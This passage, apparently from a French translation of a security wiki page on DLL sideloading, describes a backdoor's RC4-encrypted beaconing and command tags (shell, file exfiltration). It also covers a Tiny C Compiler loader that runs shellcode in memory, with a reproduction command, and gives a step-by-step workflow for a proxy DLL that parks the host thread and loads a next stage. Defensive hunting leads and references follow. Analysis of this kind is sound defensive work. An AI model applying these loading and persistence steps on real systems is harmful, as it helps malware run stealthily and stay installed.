- Les balises de communication construisent un profil d’hôte délimité par des points, ajoutent le préfixe `4Q`, puis chiffrent le tout avec RC4 à l’aide de la clé `vAuig34%^325hGV` avant de l’envoyer via `HttpSendRequestA` sur HTTPS. Les réponses sont déchiffrées avec RC4 et distribuées selon un commutateur de balises (`4T` shell, `4V` exécution de processus, `4W/4X` écriture de fichier, `4Y` lecture/exfiltration, `4\\` désinstallation, `4` énumération des lecteurs/fichiers + cas de transfert par blocs).
- Le mode d’exécution est déterminé par les arguments de la ligne de commande : sans argument = installer la persistance (service/clé Run) pointant vers `-i` ; `-i` relance le processus avec `-k` ; `-k` ignore l’installation et exécute la charge utile.

Autre chargeur observé
- La même intrusion a déposé Tiny C Compiler et exécuté `svchost.exe -nostdlib -run conf.c` depuis `C:\ProgramData\USOShared\`, avec `libtcc.dll` à côté. Le code source C fourni par l’attaquant intégrait le shellcode, le compilait et l’exécutait en mémoire sans écrire de PE sur le disque. Reproduire avec :

```cmd
C:\ProgramData\USOShared\tcc.exe -nostdlib -run conf.c
```

- Cette étape de compilation et d’exécution basée sur TCC a importé `Wininet.dll` au moment de l’exécution et récupéré un shellcode de deuxième étape depuis une URL codée en dur, fournissant ainsi un chargeur flexible qui se fait passer pour une exécution du compilateur.

## <span class="translation-source-anchor" id="signed-host-sideloading-with-export-proxying--host-thread-parking"></span>Chargement latéral d’un hôte signé avec proxy des exports + mise en attente du thread de l’hôte

Certaines chaînes de chargement latéral de DLL ajoutent des **mécanismes de stabilité** pour que l’hôte légitime reste actif assez longtemps afin de charger proprement les étapes suivantes, au lieu de planter après le chargement de la DLL malveillante.<sup>[[11]](#references)</sup>

Motif observé
- Déposer un EXE de confiance à côté d’une DLL malveillante, en utilisant le nom de dépendance attendu, tel que `version.dll`.
- La DLL malveillante **transmet chaque export attendu** à la véritable DLL système (par exemple `%SystemRoot%\\System32\\version.dll`), afin que la résolution des imports réussisse toujours et que le processus hôte continue de fonctionner.
- Après son chargement, la DLL malveillante **modifie le point d’entrée de l’hôte** pour que le thread principal entre dans une boucle `Sleep` infinie, plutôt que de se terminer ou d’exécuter des chemins de code qui mettraient fin au processus.
- Un nouveau thread effectue le véritable travail malveillant : il déchiffre le nom ou le chemin de la DLL de l’étape suivante (RC4/XOR sont courants), puis la lance avec `LoadLibrary`.

Pourquoi c’est important
- Le proxying normal de DLL préserve la compatibilité des API, mais ne garantit pas que l’hôte reste actif assez longtemps pour les étapes suivantes.
- Mettre le thread principal en attente dans `Sleep(INFINITE)` est un moyen simple de garder le processus signé en mémoire pendant que le chargeur effectue le déchiffrement, la préparation des étapes ou l’amorçage réseau dans un thread de travail.
- Une recherche limitée aux `DllMain` suspects peut manquer ce motif si le comportement intéressant survient après la modification du point d’entrée de l’hôte et le démarrage d’un thread secondaire.

Flux de travail minimal
1. Copier l’EXE de l’hôte signé et déterminer quelle DLL il résout depuis le répertoire local.
2. Construire une DLL proxy qui exporte les mêmes fonctions et les transmet à la DLL légitime.
3. Dans `DllMain(DLL_PROCESS_ATTACH)`, créer un thread de travail.
4. Depuis ce thread, modifier le point d’entrée de l’hôte ou la routine de démarrage du thread principal pour qu’il boucle sur `Sleep`.
5. Déchiffrer le nom/la configuration de la DLL de l’étape suivante et appeler `LoadLibrary` ou mapper manuellement la charge utile.

Pistes défensives
- Des processus signés qui chargent `version.dll` ou des bibliothèques courantes similaires depuis leur propre répertoire d’application plutôt que depuis `System32`.
- Des correctifs mémoire au point d’entrée du processus peu après le chargement de l’image, en particulier des sauts/appels redirigés vers `Sleep`/`SleepEx`.
- Des threads créés par une DLL proxy qui appellent immédiatement `LoadLibrary` sur une seconde DLL dont le nom a été déchiffré.
- Des DLL proxy exportant toutes les fonctions, placées à côté d’exécutables de fournisseurs dans des répertoires de préparation accessibles en écriture tels que `ProgramData`, `%TEMP%` ou des chemins d’archives décompressées.

## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Red Canary – Analyses de renseignement : janvier 2026](https://redcanary.com/blog/threat-intelligence/intelligence-insights-january-2026/)
- [2] [CVE-2025-1729 - Élévation de privilèges à l’aide de TPQMAssistant.exe](https://trustedsec.com/blog/cve-2025-1729-privilege-escalation-using-tpqmassistant-exe)
- [3] [Microsoft Store - TPQM Assistant UWP](https://apps.microsoft.com/detail/9mz08jf4t3ng)
- [4] [Pranay Bafna – TCAPT : détournement de DLL](https://medium.com/@pranaybafna/tcapt-dll-hijacking-888d181ede8e)
- [5] [cocomelonc – Détournement de DLL dans Windows. Exemple simple en C.](https://cocomelonc.github.io/pentest/2021/09/24/dll-hijacking-1.html)
- [6] [Check Point Research – Nimbus Manticore déploie un nouveau maliciel ciblant l’Europe](https://research.checkpoint.com/2025/nimbus-manticore-deploys-new-malware-targeting-europe/)
- [7] [TrustedSec – Hack-cessibility : quand les détournements de DLL rencontrent les assistants Windows](https://trustedsec.com/blog/hack-cessibility-when-dll-hijacks-meet-windows-helpers)
- [8] [PoC – api0cradle/Narrator-dll](https://github.com/api0cradle/Narrator-dll)
- [9] [Moniteur de processus Sysinternals](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [10] [Unit 42 – Doubles numériques : anatomie de campagnes d’usurpation d’identité en évolution distribuant Gh0st RAT](https://unit42.paloaltonetworks.com/impersonation-campaigns-deliver-gh0st-rat/)
- [11] [Unit 42 – Convergence des intérêts : analyse des groupes de menaces ciblant un gouvernement d’Asie du Sud-Est](https://unit42.paloaltonetworks.com/espionage-campaigns-target-se-asian-government-org/)
- [12] [Check Point Research – Au cœur d’Ink Dragon : révélation du réseau de relais et du fonctionnement interne d’une opération offensive furtive](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [13] [Rapid7 – La porte dérobée Chrysalis : analyse approfondie de la boîte à outils de Lotus Blossom](https://www.rapid7.com/blog/post/tr-chrysalis-backdoor-dive-into-lotus-blossoms-toolkit)
- [14] [0xdf – Chaîne HTB Bruno ZipSlip → détournement de DLL](https://0xdf.gitlab.io/2026/02/24/htb-bruno.html)
- [15] [Unit 42 – Suivi des campagnes d’espionnage de 2026 de l’APT iranien Screening Serpens](https://unit42.paloaltonetworks.com/tracking-iran-apt-screening-serpens/)
- [16] [Microsoft Learn – Élément `<appDomainManagerAssembly>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagerassembly-element)
- [17] [Microsoft Learn – Élément `<appDomainManagerType>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/appdomainmanagertype-element)
- [18] [Microsoft Learn – Élément `<probing>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/probing-element)
- [19] [Microsoft Learn – Élément `<bypassTrustedAppStrongNames>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/bypasstrustedappstrongnames-element)
- [20] [Microsoft Learn – Élément `<publisherPolicy>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/runtime/publisherpolicy-element)
- [21] [Microsoft Learn – Élément `<requiredRuntime>`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/startup/requiredruntime-element)
- [22] [Check Point Research – À toute allure : opérations de Nimbus Manticore pendant le conflit iranien](https://research.checkpoint.com/2026/fast-and-furious-nimbus-manticore-operations-during-the-iranian-conflict/)
- [23] [Microsoft Learn – Actions des tâches](https://learn.microsoft.com/en-us/windows/win32/taskschd/task-actions)
- [24] [MITRE ATT&CK – T1574.014 AppDomainManager](https://attack.mitre.org/techniques/T1574/014/)
- [25] [Unit 42 – CL-STA-1062 cible des gouvernements et des infrastructures critiques d’Asie du Sud-Est](https://unit42.paloaltonetworks.com/cl-sta-1062-tinyrct-backdoor/)
- [26] [Elastic Security Labs – Reconstitution et détection du détournement de l’ordre de recherche des DLL Windows avec Elastic Defend 9.5.0](https://www.elastic.co/security-labs/threat-command/dll-search-order-hijacking-elastic-defend)
- [27] [Microsoft Learn – Création de bibliothèques natives avec Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/libraries)
- [28] [Microsoft Learn – Exports natifs avec Native AOT](https://learn.microsoft.com/en-us/dotnet/core/deploying/native-aot/interop#native-exports)
- [29] [Microsoft Learn – ModuleInitializerAttribute](https://learn.microsoft.com/en-us/dotnet/api/system.runtime.compilerservices.moduleinitializerattribute?view=net-7.0)
- [30] [Microsoft Learn – Ordre de recherche des bibliothèques de liens dynamiques](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [31] [Microsoft Learn – Format PE](https://learn.microsoft.com/en-us/windows/win32/debug/pe-format)
- [32] [FortiGuard Labs – Découverte d’une variante de SectopRAT intégrée à un logiciel légitime](https://www.fortinet.com/blog/threat-research/uncovering-a-sectoprat-variant-embedded-in-legitimate-software)
- [33] [Mandiant – Voler le LIGHTSHOW (première partie)](https://cloud.google.com/blog/topics/threat-intelligence/lightshow-north-korea-unc2970/)
- [34] [Kaspersky Securelist – Opération FlashHole](https://securelist.com/lazarus-operation-flashhole/121541/)
- [35] [Kaspersky Securelist – NetamLoader, framework de chargement .NET basé sur XAML](https://securelist.com/netamloader/121676)
- [36] [ESET Research – SlippyNunchucks détourne le mécanisme de promotion de marque de la méthode de saisie Sogou pour distribuer des logiciels malveillants](https://welivesecurity.com/en/eset-research/slippynunchucks-hijacks-sogou-input-methods-brand-promotion-mechanism-to-distribute-malware)
